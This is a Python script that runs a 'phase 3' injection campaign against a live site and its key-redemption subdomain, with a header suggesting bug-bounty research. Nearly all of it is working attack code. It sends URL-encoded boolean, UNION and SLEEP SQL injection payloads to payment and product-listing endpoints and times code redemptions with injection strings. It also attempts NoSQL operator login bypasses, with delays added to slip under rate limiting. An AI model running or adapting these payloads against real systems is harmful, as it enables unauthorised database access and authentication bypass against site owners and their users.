#!/usr/bin/env python3
"""
Aigun Phase 3 — Smart Injection
- URL-encoded blind boolean (= was being eaten by URL parser)
- Delays to avoid 429
- categoryId integer injection
- CDK timing analysis
- Commodity limit/page/ORDER BY injection
"""
import requests, json, time, os, urllib3, statistics
urllib3.disable_warnings()

OUTPUT_DIR = os.path.join(os.path.dirname(__file__), "aigun-inject-results")
os.makedirs(OUTPUT_DIR, exist_ok=True)

DELAY = 2.5  # seconds between requests to avoid 429

s = requests.Session()
s.headers.update({
    "X-Intigriti-Research": "Shadowdown",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Accept": "application/json, text/html, */*",
    "Accept-Language": "en-US,en;q=0.9",
    "Origin": "https://aigun.online",
    "Referer": "https://aigun.online/item/5",
})
s.verify = False

# Get session
print("[*] Getting session...")
r = s.get("https://aigun.online/item/5", timeout=15)
print(f"    Status: {r.status_code} | Cookies: {dict(s.cookies)}")
time.sleep(DELAY)

r2 = s.get("https://key.aigun.online/", timeout=15)
print(f"    Key page: {r2.status_code} | Cookies: {dict(s.cookies)}")
time.sleep(DELAY)

results = []
def probe(name, url, method="GET", body=None, raw_qs=None):
    """Fire probe with delay."""
    time.sleep(DELAY)
    t0 = time.time()
    try:
        if method == "POST":
            r = s.post(url, json=body, timeout=12)
        elif raw_qs:
            # Use raw query string to control URL encoding ourselves
            full_url = f"{url}?{raw_qs}"
            r = s.get(full_url, timeout=12)
        else:
            r = s.get(url, timeout=12)
        elapsed = time.time() - t0
        
        result = {
            "name": name, "status": r.status_code,
            "time_ms": round(elapsed * 1000), "len": len(r.text),
            "body": r.text[:1000],
        }
        results.append(result)
        
        marker = ""
        if r.status_code == 429:
            marker = " [RATE LIMITED]"
        elif result["len"] not in [42, 96, 229, 26, 28, 41, 24, 1084, 1367]:
            marker = " [UNUSUAL SIZE]"
        
        print(f"  [{r.status_code}] {elapsed*1000:>6.0f}ms {len(r.text):>5}b  {name}{marker}")
        if len(r.text) < 400:
            print(f"       {r.text[:300]}")
        return result
    except Exception as e:
        elapsed = time.time() - t0
        print(f"  [ERR] {elapsed*1000:>6.0f}ms       {name}: {e}")
        return None

# ═══════════════════════════════════════════════════════════════════════
# TEST 1: PAY ENDPOINT — URL-ENCODED BLIND BOOLEAN
# The = sign was being parsed as query param separator
# Now we URL-encode everything properly in raw query strings
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("TEST 1: Pay Endpoint — Properly URL-Encoded Blind Boolean")
print("="*70)

pay_base = "https://aigun.online/user/api/index/pay"

# Baselines
probe("pay BASE 5",       pay_base, raw_qs="itemId=5")
probe("pay BASE 3",       pay_base, raw_qs="itemId=3")
probe("pay BASE 0",       pay_base, raw_qs="itemId=0")

# Blind boolean — URL encode spaces and = signs
# %20 = space, %3D = equals, %27 = quote, %2D%2D = --
probe("pay BOOL T: 5%20AND%201%3D1",       pay_base, raw_qs="itemId=5%20AND%201%3D1")
probe("pay BOOL F: 5%20AND%201%3D2",       pay_base, raw_qs="itemId=5%20AND%201%3D2")
probe("pay BOOL T: 5%20AND%202%3E1",       pay_base, raw_qs="itemId=5%20AND%202%3E1")
probe("pay BOOL F: 5%20AND%201%3E2",       pay_base, raw_qs="itemId=5%20AND%201%3E2")
probe("pay BOOL T: 5%20OR%201%3D1",        pay_base, raw_qs="itemId=5%20OR%201%3D1")

# Math expressions
probe("pay MATH: 6-1",                     pay_base, raw_qs="itemId=6-1")
probe("pay MATH: 4%2B1",                   pay_base, raw_qs="itemId=4%2B1")  # 4+1
probe("pay MATH: 10%2F2",                  pay_base, raw_qs="itemId=10%2F2")  # 10/2
probe("pay MATH: 5%2A1",                   pay_base, raw_qs="itemId=5%2A1")  # 5*1

# UNION — URL encoded
probe("pay UNION1: 5%20UNION%20SELECT%201",           pay_base, raw_qs="itemId=5%20UNION%20SELECT%201")
probe("pay UNION2: 5%20UNION%20SELECT%201%2C2",       pay_base, raw_qs="itemId=5%20UNION%20SELECT%201%2C2")
probe("pay UNION3: 5%20UNION%20SELECT%201%2C2%2C3",   pay_base, raw_qs="itemId=5%20UNION%20SELECT%201%2C2%2C3")
probe("pay UNIONver: 0%20UNION%20SELECT%20%40%40version", pay_base, raw_qs="itemId=0%20UNION%20SELECT%20%40%40version")

# Time-based — URL encoded
probe("pay SLEEP0: 5%20AND%20SLEEP(0)",     pay_base, raw_qs="itemId=5%20AND%20SLEEP(0)")
probe("pay SLEEP3: 5%20AND%20SLEEP(3)",     pay_base, raw_qs="itemId=5%20AND%20SLEEP(3)")

# String context (quoted)
probe("pay STR: 5%27%20AND%20%271%27%3D%271", pay_base, raw_qs="itemId=5%27%20AND%20%271%27%3D%271")  # 5' AND '1'='1
probe("pay STR: 5%27%20AND%20%271%27%3D%272", pay_base, raw_qs="itemId=5%27%20AND%20%271%27%3D%272")  # 5' AND '1'='2

# ═══════════════════════════════════════════════════════════════════════
# TEST 2: COMMODITY — categoryId & ORDER BY INJECTION
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("TEST 2: Commodity — categoryId, limit, ORDER BY")
print("="*70)

comm_url = "https://aigun.online/user/api/index/commodity"

# Baseline
probe("comm BASE cat=3",    comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": 3})
probe("comm BASE cat=1",    comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": 1})
probe("comm BASE cat=0",    comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": 0})
probe("comm BASE cat=999",  comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": 999})
probe("comm BASE cat=-1",   comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": -1})

# categoryId blind boolean (integer context)
probe("comm catBOOL T: 3 AND 1=1",  comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": "3 AND 1=1"})
probe("comm catBOOL F: 3 AND 1=2",  comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": "3 AND 1=2"})
probe("comm catBOOL T: 3 AND 2>1",  comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": "3 AND 2>1"})
probe("comm catBOOL F: 3 AND 1>2",  comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": "3 AND 1>2"})

# categoryId UNION
probe("comm catUNION 1",    comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": "0 UNION SELECT 1"})
probe("comm catUNION 3",    comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": "0 UNION SELECT 1,2,3"})
probe("comm catUNION ver",  comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": "0 UNION SELECT @@version"})

# categoryId SLEEP
probe("comm catSLEEP 0",    comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": "3 AND SLEEP(0)"})
probe("comm catSLEEP 3",    comm_url, method="POST", body={"keywords": "", "limit": 10, "page": 1, "categoryId": "3 AND SLEEP(3)"})

# ORDER BY injection via limit
probe("comm limit ORDER1",  comm_url, method="POST", body={"keywords": "", "limit": "10 ORDER BY 1", "page": 1})
probe("comm limit ORDER99", comm_url, method="POST", body={"keywords": "", "limit": "10 ORDER BY 99", "page": 1})

# page injection
probe("comm page BOOL T",   comm_url, method="POST", body={"keywords": "", "limit": 10, "page": "1 AND 1=1"})
probe("comm page BOOL F",   comm_url, method="POST", body={"keywords": "", "limit": 10, "page": "1 AND 1=2"})
probe("comm page SLEEP3",   comm_url, method="POST", body={"keywords": "", "limit": 10, "page": "1 AND SLEEP(3)"})

# ═══════════════════════════════════════════════════════════════════════
# TEST 3: CDK TIMING ATTACK — HIGH PRECISION
# Same payload, measure response time variance
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("TEST 3: CDK Timing Analysis")
print("="*70)

cdk_url = "https://key.aigun.online/api/redeem"

# Collect timing samples for different inputs
timing_tests = {
    "clean_16char":    "AAAA1111BBBB2222",
    "clean_short":     "AAAA",
    "clean_long":      "AAAA1111BBBB2222CCCC3333",
    "sqli_tick":       "'",
    "sqli_or":         "' OR '1'='1",
    "sqli_union":      "' UNION SELECT 1--",
    "sqli_sleep":      "' AND SLEEP(1)--",
    "sqli_16_tick":    "AAAA'BBBCCCDDDD",
    "nosql_ne":        '{"$ne":null}',
    "format_valid_1":  "XXXX-YYYY-ZZZZ-WWWW",
    "format_valid_2":  "1234567890123456",
    "format_valid_3":  "ABCD-EFGH-IJKL-MNOP",
    "all_zeros":       "0000000000000000",
    "all_ones":        "1111111111111111",
}

for label, code_val in timing_tests.items():
    times = []
    for i in range(3):
        time.sleep(DELAY)
        t0 = time.time()
        try:
            if isinstance(code_val, str):
                r = s.post(cdk_url, json={"code": code_val}, timeout=12)
            else:
                r = s.post(cdk_url, json={"code": code_val}, timeout=12)
            elapsed = (time.time() - t0) * 1000
            times.append(elapsed)
        except:
            times.append(-1)
    
    avg = statistics.mean([t for t in times if t > 0]) if any(t > 0 for t in times) else -1
    std = statistics.stdev([t for t in times if t > 0]) if len([t for t in times if t > 0]) > 1 else 0
    marker = " ***" if avg > 300 else ""
    print(f"  CDK [{label:20s}]  avg={avg:>7.1f}ms  std={std:>6.1f}ms  samples={[round(t) for t in times]}{marker}")

# ═══════════════════════════════════════════════════════════════════════
# TEST 4: LOGIN — NOSQL OPERATOR INJECTION (DIFFERENT SHAPES)
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("TEST 4: Login NoSQLi Operator Shapes")
print("="*70)

login_url = "https://aigun.online/user/api/authentication/login"

# Different NoSQLi shapes for login bypass
probe("login baseline",           login_url, method="POST", body={"username": "admin", "password": "admin"})
probe("login nosql $ne",          login_url, method="POST", body={"username": {"$ne": ""}, "password": {"$ne": ""}})
probe("login nosql $gt",          login_url, method="POST", body={"username": {"$gt": ""}, "password": {"$gt": ""}})
probe("login nosql $regex",       login_url, method="POST", body={"username": {"$regex": ".*"}, "password": {"$regex": ".*"}})
probe("login nosql $exists",      login_url, method="POST", body={"username": {"$exists": True}, "password": {"$exists": True}})
probe("login nosql $where",       login_url, method="POST", body={"$where": "1==1"})
probe("login nosql $or",          login_url, method="POST", body={"$or": [{"username": "admin"}, {"username": {"$ne": ""}}], "password": {"$ne": ""}})
probe("login nosql array",        login_url, method="POST", body={"username[]": "admin", "password[]": "admin"})

# Form-urlencoded with bracket notation
probe("login bracket ne",         login_url, method="POST", body={"username[$ne]": "", "password[$ne]": ""})
probe("login bracket gt",         login_url, method="POST", body={"username[$gt]": "", "password[$gt]": ""})
probe("login bracket regex",      login_url, method="POST", body={"username[$regex]": ".*", "password[$regex]": ".*"})

# ═══════════════════════════════════════════════════════════════════════
# SAVE & DIFFERENTIAL ANALYSIS
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("DIFFERENTIAL ANALYSIS")
print("="*70)

ts = time.strftime("%Y%m%d_%H%M%S")
with open(os.path.join(OUTPUT_DIR, f"phase3_results_{ts}.json"), "w", encoding="utf-8") as f:
    json.dump(results, f, indent=2, ensure_ascii=False)

# Group by test prefix and find size/status differentials
groups = {}
for r in results:
    prefix = r["name"].split(":")[0].strip() if ":" in r["name"] else r["name"].split()[0]
    if prefix not in groups:
        groups[prefix] = []
    groups[prefix].append(r)

for prefix, probes in sorted(groups.items()):
    sizes = set(p["len"] for p in probes)
    statuses = set(p["status"] for p in probes)
    times_list = [p["time_ms"] for p in probes]
    
    if len(sizes) > 1 or len(statuses) > 1 or (max(times_list) > 3000):
        print(f"\n  [!] DIFF in '{prefix}'")
        print(f"      Sizes: {sorted(sizes)} | Statuses: {sorted(statuses)} | Times: {times_list}")
        for p in probes:
            flag = " **" if p["len"] != probes[0]["len"] or p["status"] != probes[0]["status"] or p["time_ms"] > 3000 else ""
            print(f"        [{p['status']}] {p['len']:>5}b {p['time_ms']:>5}ms  {p['name']}{flag}")

print(f"\nTotal: {len(results)} probes | Saved: aigun-inject-results/phase3_results_{ts}.json")
